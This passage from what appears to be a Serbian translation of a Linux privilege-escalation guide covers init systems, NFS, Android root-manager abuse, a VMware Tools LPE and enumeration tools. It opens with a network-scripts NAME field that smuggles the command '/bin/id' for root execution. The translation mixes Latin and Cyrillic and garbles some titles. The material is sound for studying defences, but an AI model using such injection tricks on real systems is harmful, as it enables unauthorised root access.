NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Obratite pažnju na razmak između Network i /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd i rc.d**

Direktorijum `/etc/init.d` sadrži **skripte** za System V init (SysVinit), **klasični Linux sistem za upravljanje servisima**. Obuhvata skripte za `start`, `stop`, `restart` i ponekad `reload` servisa. Mogu se izvršavati direktno ili putem simboličkih veza u direktorijumu `/etc/rc?.d/`. Alternativna putanja u sistemima Redhat je `/etc/rc.d/init.d`.

S druge strane, `/etc/init` povezuje se sa **Upstart-om**, novijim sistemom za **upravljanje servisima** koji je uveo Ubuntu i koji koristi konfiguracione datoteke za zadatke upravljanja servisima. Uprkos prelasku na Upstart, SysVinit skripte se i dalje koriste uz Upstart konfiguracije zahvaljujući sloju kompatibilnosti u Upstart-u.

**systemd** se pojavljuje kao savremeni upravljač inicijalizacijom i servisima, nudeći napredne funkcije kao što su pokretanje demona na zahtev, upravljanje automatskim montiranjem i snimci stanja sistema. Datoteke organizuje u `/usr/lib/systemd/` za distribucione pakete i `/etc/systemd/system/` za izmene administratora, čime se pojednostavljuje administracija sistema.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Ostale dosetke

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Eskalacija privilegija preko NFS-a


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Izlazak iz ograničenih ljuski


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Оквири за root приступ на Android-у: злоупотреба канала менаџера

Оквири за root приступ на Android-у често пресрећу системски позив како би корисничком простору изложили привилеговане функције језгра. Слаба аутентификација менаџера (нпр. провере потписа засноване на редоследу FD-ова или слаби механизми за лозинке) може локалној апликацији омогућити да се лажно представи као менаџер и добије root привилегије на уређајима који већ имају root приступ. Сазнајте више и погледајте детаље експлоатације овде:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>LPE у VMware Tools-у путем откривања сервиса заснованог на регуларним изразима (CWE-426) (CVE-2025-41244)

Откривање сервиса у VMware Tools/Aria Operations-у помоћу регуларних израза може да издвоји путању до бинарне датотеке из командне линије процеса и да је изврши са параметром -v у привилегованом контексту. Превише попустљиви обрасци (нпр. коришћењем \S) могу да одговарају слушајућим процесима које је нападач поставио на локације у које може да се уписује (нпр. /tmp/httpd), што доводи до извршавања као root (CWE-426: непоуздана путања претраге).<sup>[[27]](#references)</sup>

Сазнајте више и погледајте уопштени образац применљив на друге системе за откривање и надзор овде:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Безбедносне заштите језгра

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Додатна помоћ

[Статичке Impacket бинарне датотеке](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Алатке за ескалацију привилегија на Linux/Unix системима

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Најбоља алатка за проналажење вектора локалне ескалације привилегија на Linux-у:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(опција -t)\
**Alat za enumeraciju**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Provera eskalacije privilegija na Unix-u:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Provera privilegija na Linuxu:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Откривање рањивости језгра на Linux-у и Mac-у [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit:** _**multi/recon/local_exploit_suggester**_\
**Predlagač Linux eksploita:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (физички приступ):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Збирка додатних скрипти**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [0xdf – HTB Planning (ескалација привилегија преко Crontab UI-ја, поновна употреба акредитива zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: фалсификовани .text_sig терет за монитор који покреће cron](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: zaobilaženje Neighborhood Watch-a (otmica sudo env_keep PATH promenljive)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Osnove eskalacije privilegija u Linuxu](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Vodič za eskalaciju privilegija u Linuxu](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Napad i odbrana: tehnike eskalacije privilegija u Linuxu iz 2016.](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Niko ne očekuje izvršavanje komandi!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (eskalacija privilegija u Linuxu)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – vodič kroz laboratorijske vežbe - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Saveti i trikovi za eskalaciju privilegija u Linuxu](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: alat za enumeraciju Linuxa i eskalaciju privilegija](https://github.com/rtcrowley/linux-private-i)
- [14] [Šta je utičnica?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds) – prikaz rešenja](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Pristupite D-BUS-u](https://www.linuxjournal.com/article/7744)
- [17] [SUID izvršne datoteke: eskalacija privilegija u Linuxu](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo, 2. deo – eskalacija privilegija u Linuxu](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Kako upravljati ACL-ovima u Linuxu](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [root pristup na Redhat/CentOS-u putem network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Šta je systemd?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (ubacivanje aritmetičkih izraza u Bash putem zapisnika, čitav lanac)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash priručnik – BASH_ENV (datoteka za pokretanje u neinteraktivnom režimu)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB окружење (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR privesc preko simboličke veze)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (kopiranje pg_basebackup putem cron-a → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Назовите это, VMware это упростит (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Повишење привилегија путем Sudo chroot-а](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – рањивости за повишење привилегија у Sudo-у CVE-2025-32462 и CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Pregledano](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – директоријуми PYC складишта](https://peps.python.org/pep-3147/)
- [32] [Документација за Python importlib](https://docs.python.org/3/library/importlib.html)
- [33] [проблема № 74 в polkit/polkit](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Твит @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com – евидентирање лозинки у Linux-у](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at – детаљи о трци услова у logrotate-у](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Документација за Python 3.10 – `site` и датотеке за конфигурацију путање](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
